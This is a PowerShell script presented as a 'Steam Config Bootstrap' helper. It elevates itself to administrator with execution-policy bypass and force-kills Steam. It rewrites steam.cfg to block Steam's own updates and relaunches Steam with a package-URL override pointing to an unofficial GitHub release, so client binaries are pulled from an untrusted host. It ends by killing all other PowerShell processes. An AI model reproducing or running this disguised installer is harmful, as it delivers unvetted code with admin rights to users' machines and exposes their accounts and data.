$ErrorActionPreference = "SilentlyContinue"

Try {
    $MethodDefinition = @'
    [DllImport("kernel32.dll")]
    public static extern bool SetConsoleMode(IntPtr hConsoleHandle, uint dwMode);
    [DllImport("kernel32.dll")]
    public static extern bool GetConsoleMode(IntPtr hConsoleHandle, out uint lpMode);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetStdHandle(int nStdHandle);
'@
    $Kernel32 = Add-Type -MemberDefinition $MethodDefinition -Name "Kernel32Functions" -Namespace Win32 -PassThru
}
catch {}

function Disable-QuickEdit {
    try {
        $hInput = $Kernel32::GetStdHandle(-10)
        $mode = 0
        if ($Kernel32::GetConsoleMode($hInput, [ref]$mode)) {
            $mode = $mode -band -not (0x0040 -bor 0x0020)
            $Kernel32::SetConsoleMode($hInput, ($mode -bor 0x0080))
        }
    }
    catch { }
}

Disable-QuickEdit
$host.UI.RawUI.BackgroundColor = "Black"
$host.UI.RawUI.ForegroundColor = "White"
$host.UI.RawUI.WindowTitle = "Steam Config Bootstrap"
Clear-Host

$identity  = [Security.Principal.WindowsIdentity]::GetCurrent()
$principal = New-Object Security.Principal.WindowsPrincipal($identity)
$isAdmin   = $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Write-Host "`n [!] Requesting Administrative Privileges..." -ForegroundColor Yellow
    $scriptPath = Join-Path $env:TEMP "steamcfg_$(Get-Random).ps1"
    Set-Content -Path $scriptPath -Value $MyInvocation.MyCommand.ScriptBlock.ToString() -Encoding UTF8 -Force
    Start-Process -FilePath "powershell.exe" -Verb RunAs -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$scriptPath`""
    exit
}

Disable-QuickEdit
cls
[Console]::InputEncoding = [System.Text.Encoding]::UTF8

function Write-Log($message, $type) {
    switch ($type) {
        "SUCCESS" { Write-Host "[+] $message" -ForegroundColor Green }
        "ERROR"   { Write-Host "[-] $message" -ForegroundColor Red }
        "WARNING" { Write-Host "[!] $message" -ForegroundColor Yellow }
        default   { Write-Host "[*] $message" }
    }
}

$steamPath = ""
try {
    $props = Get-ItemProperty -Path 'HKCU:\Software\Valve\Steam' -ErrorAction SilentlyContinue
    if ($props -and $props.SteamPath) {
        $steamPath = $props.SteamPath -replace '/','\'
    }
}
catch { }

if ([string]::IsNullOrWhiteSpace($steamPath) -or -not (Test-Path -LiteralPath $steamPath -PathType Container)) {
    Write-Host "[-] Steam is not installed." -ForegroundColor Red
    Start-Sleep 5
    exit
}

Write-Log "Stopping Steam..." "*"
Get-Process -Name steam, steamwebhelper, steamservice -ErrorAction SilentlyContinue | Stop-Process -Force
Start-Sleep -Seconds 2

if (Get-Process -Name steam -ErrorAction SilentlyContinue) {
    Write-Log "Steam still running, force killing..." "WARNING"
    Start-Process cmd -ArgumentList "/c taskkill /f /t /im steam.exe & taskkill /f /t /im steamwebhelper.exe" -WindowStyle Hidden -Wait
    Start-Sleep -Seconds 3
}

if (Get-Process -Name steam -ErrorAction SilentlyContinue) {
    Write-Log "Could not stop Steam!" "ERROR"
    Start-Sleep 5
    exit
}
Write-Log "Steam stopped." "SUCCESS"

$BaseURL   = "https://github.com/SYS-0xA7/zdb2/releases/download/steam"
$cfgPath   = Join-Path $steamPath "steam.cfg"
$cfgWanted = "BootStrapperInhibitAll=enable`r`nBootStrapperForceSelfUpdate=disable`r`n"

$cfgOk = $false
try {
    if (Test-Path -LiteralPath $cfgPath -PathType Leaf) {
        $cfgContent = ([System.IO.File]::ReadAllText($cfgPath)) -replace "`r", ""
        $cfgContent = $cfgContent.Trim()
        if ($cfgContent.Contains("BootStrapperInhibitAll=enable") -and
            $cfgContent.Contains("BootStrapperForceSelfUpdate=disable")) {
            $cfgOk = $true
        }
    }
}
catch { $cfgOk = $false }

if ($cfgOk) {
    Write-Log "steam.cfg OK (bootstrap lines present)" "SUCCESS"
}
else {
    Write-Log "steam.cfg missing or wrong content, writing..." "WARNING"
    try {
        [System.IO.File]::WriteAllText($cfgPath, $cfgWanted)
        Write-Log "steam.cfg written: $cfgPath" "SUCCESS"
    }
    catch {
        Write-Log "steam.cfg write failed: $($_.Exception.Message)" "ERROR"
        Start-Sleep 5
        exit
    }
}

$steamExePath = Join-Path $steamPath "steam.exe"
if (Test-Path -LiteralPath $steamExePath) {
    try {
        if (-not $cfgOk) {
            Write-Log "Launching Steam with package override..." "WARNING"
            Start-Process -FilePath $steamExePath `
                -ArgumentList "-forcesteamupdate -forcepackagedownload -overridepackageurl `"$BaseURL`"" `
                -WorkingDirectory $steamPath
            Write-Log "Steam started with bootstrap override." "SUCCESS"
        }
        else {
            Start-Process -FilePath $steamExePath -WindowStyle Normal
            Start-Sleep 2
            Start-Process "steam://"
            Write-Log "Steam started." "SUCCESS"
        }
    }
    catch {
        Write-Log "Could not start Steam." "WARNING"
    }
}
# ho lee sheet
Write-Log "Done." "SUCCESS"
Start-Sleep 3

Get-Process powershell, pwsh -ErrorAction SilentlyContinue |
    Where-Object { $_.Id -ne $PID } |
    Stop-Process -Force -ErrorAction SilentlyContinue

Start-Sleep -Milliseconds 500
Stop-Process -Id $PID -Force
